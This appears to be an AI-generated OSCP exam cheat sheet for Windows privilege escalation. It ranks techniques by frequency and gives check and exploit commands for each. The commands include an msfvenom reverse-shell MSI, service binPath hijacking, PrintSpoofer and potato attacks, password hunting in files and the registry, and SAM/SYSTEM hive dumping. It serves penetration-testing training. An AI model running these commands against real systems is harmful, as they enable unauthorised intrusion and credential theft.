
---

# 🔹 LEVEL 1 – “Free Points” Windows Paths (Very Common, Easy–Medium)

These show up **almost every OSCP set**.

---

### 1. **AlwaysInstallElevated**

**Difficulty:** ⭐⭐  
**Frequency:** 🔥🔥🔥🔥🔥

**Check**

```powershell
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
```

If both = `0x1` → 🔥🔥🔥 FREE ROOT

**Exploit**

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=IP LPORT=4444 -f msi > shell.msi
msiexec /quiet /qn /i shell.msi
```

---

### 2. **Unquoted Service Path**

**Difficulty:** ⭐⭐  
**Frequency:** 🔥🔥🔥🔥🔥

**Check**

```cmd
wmic service get name,displayname,pathname,startmode
```

Look for:

```
C:\Program Files\Some Folder\service.exe
```

(no quotes)

**Exploit**

Drop payload in:

```
C:\Program.exe
```

Restart service → root

---

### 3. **Weak Service Permissions**

**Difficulty:** ⭐⭐  
**Frequency:** 🔥🔥🔥🔥🔥

**Check**

```cmd
accesschk.exe -uwcqv "Authenticated Users" *
```

or

```powershell
Get-Service
```

If you can:

- Change config
    
- Restart service
    

👉 You win

**Exploit**

```cmd
sc config <service> binPath= "C:\shell.exe"
sc start <service>
```

---

### 4. **SeImpersonatePrivilege (Juicy Potato / PrintSpoofer)**

https://jlajara.gitlab.io/Potatoes_Windows_Privesc?source=post_page-----fc0104b5a2d2---------------------------------------

**Difficulty:** ⭐⭐  
**Frequency:** 🔥🔥🔥🔥🔥

**Check**

```cmd
whoami /priv
```

If you see:

```
SeImpersonatePrivilege
```

👉 THIS IS HUGE

**Exploit**

```cmd
PrintSpoofer.exe -i -c cmd
```

OR

```cmd
JuicyPotato.exe
```

---

## 🔹 LEVEL 2 – “Classic OSCP” Paths (Medium, Very Likely)

---

### 5. **Credential Reuse (FILES / REGISTRY)**

**Difficulty:** ⭐⭐⭐  
**Frequency:** 🔥🔥🔥🔥🔥

**Check**

```cmd
dir /s *pass*
type unattended.xml
type web.config
findstr /SIM /C:"pass" *.ini *.cfg *.xml
```

Also:

```cmd
reg query HKLM /f password /t REG_SZ /s
```

**Goldmine files**

- `unattend.xml`
    
- `web.config`
    
- `.ini`
    
- scripts
    

👉 reuse creds for:

- Administrator
    
- WinRM
    
- SMB
    

---

### 6. **Startup Folder / AutoRun**

**Difficulty:** ⭐⭐⭐  
**Frequency:** 🔥🔥🔥🔥

**Check**

```cmd
dir "C:\ProgramData\Microsoft\Windows\Start Menu\Programs\Startup"
```

If writable → drop payload

---

### 7. **Scheduled Tasks**

**Difficulty:** ⭐⭐⭐  
**Frequency:** 🔥🔥🔥🔥

**Check**

```cmd
schtasks /query /fo LIST /v
```

Look for:

- Runs as SYSTEM
    
- Writable script
    

👉 Modify script → wait → root

---

### 8. **DLL Hijacking**

**Difficulty:** ⭐⭐⭐  
**Frequency:** 🔥🔥🔥

**Pattern**

- App looks for missing DLL
    
- You control directory
    

**Exploit**

- Create malicious `.dll`
    
- Place in path
    
- Restart app
    

---

## 🔹 LEVEL 3 – “Trickier but Exam-Realistic” (Medium–Hard)

---

### 9. **Token Privileges (SeBackup / SeRestore)**

**Difficulty:** ⭐⭐⭐⭐  
**Frequency:** 🔥🔥

**Check**

```cmd
whoami /priv
```

If:

- SeBackupPrivilege
    

👉 Dump SAM:

```cmd
reg save HKLM\SAM sam.save
reg save HKLM\SYSTEM system.save
```

---

### 10. **SAM / SYSTEM Dumping**

**Difficulty:** ⭐⭐⭐  
**Frequency:** 🔥🔥🔥🔥

If you get access:

```cmd
reg save HKLM\SAM sam
reg save HKLM\SYSTEM system
```

Then crack → admin creds

---

### 11. **WinPEAS / PowerUp Findings**

**Difficulty:** ⭐⭐⭐  
**Frequency:** 🔥🔥🔥🔥🔥

Run:

```cmd
winPEAS.exe
```

👉 This will literally show:

- misconfigs
    
- creds
    
- services
    

---

## 🔹 LEVEL 4 – “Rare / Hard / Last Resort”

---

### 12. **Kernel Exploits (Windows)**

**Difficulty:** ⭐⭐⭐⭐⭐  
**Frequency:** 🔥

Rare in OSCP, but possible.

---

### 13. **AV Bypass / Manual Injection**

**Difficulty:** ⭐⭐⭐⭐⭐  
**Frequency:** 🔥

Only if blocked heavily.

---

# 🔥 OSCP WINDOWS QUICK PRIORITY FLOW (EXAM MODE)

---

### Step 1 – Immediate Enum (1–2 min)

```cmd
whoami
whoami /priv
systeminfo
```

---

### Step 2 – BIG 3 CHECK (MOST IMPORTANT)

```cmd
reg query AlwaysInstallElevated
wmic service get name,pathname
whoami /priv
```

👉 (This alone solves MANY boxes)

---

### Step 3 – Services + Tasks

```cmd
sc query
schtasks /query /fo LIST /v
```

---

### Step 4 – Cred Hunting

```cmd
dir /s *pass*
type *.xml
```

---

### Step 5 – Run WinPEAS

```cmd
winPEAS.exe
```

---

# 🥇 REAL OSCP WINDOWS ROOT PROBABILITY

|Technique|Chance|
|---|---|
|SeImpersonate (Potato)|🔥🔥🔥🔥🔥|
|AlwaysInstallElevated|🔥🔥🔥🔥🔥|
|Unquoted Service Path|🔥🔥🔥🔥🔥|
|Weak Service Perms|🔥🔥🔥🔥🔥|
|Cred reuse|🔥🔥🔥🔥🔥|
|Scheduled Tasks|🔥🔥🔥🔥|
|DLL hijack|🔥🔥🔥|
|Token abuse|🔥🔥|
|Kernel exploit|🔥|

---

# ⚡ FINAL STRATEGY (VERY IMPORTANT)

For YOU (given your level + OSCP prep):

👉 Windows ≠ guesswork  
👉 Windows = **checklist execution**

Your wins will mostly come from:

1. **SeImpersonate → PrintSpoofer**
    
2. **AlwaysInstallElevated**
    
3. **Service misconfigs**
    
4. **Cred reuse**
    
5. **Scheduled tasks**
    

---

# 🧠 ONE LINE MEMORY RULE

👉 **“Privs → Services → Creds → Tasks → WinPEAS”**

---

If you want next (high value for your exam):

- 🔥 AD attack flow (this is where most people fail)
    
- 🔥 Pivoting + tunneling cheat sheet (ligolo / chisel)
    
- 🔥 Full 24h OSCP exam strategy (machine order + timing)
    

Just say 👍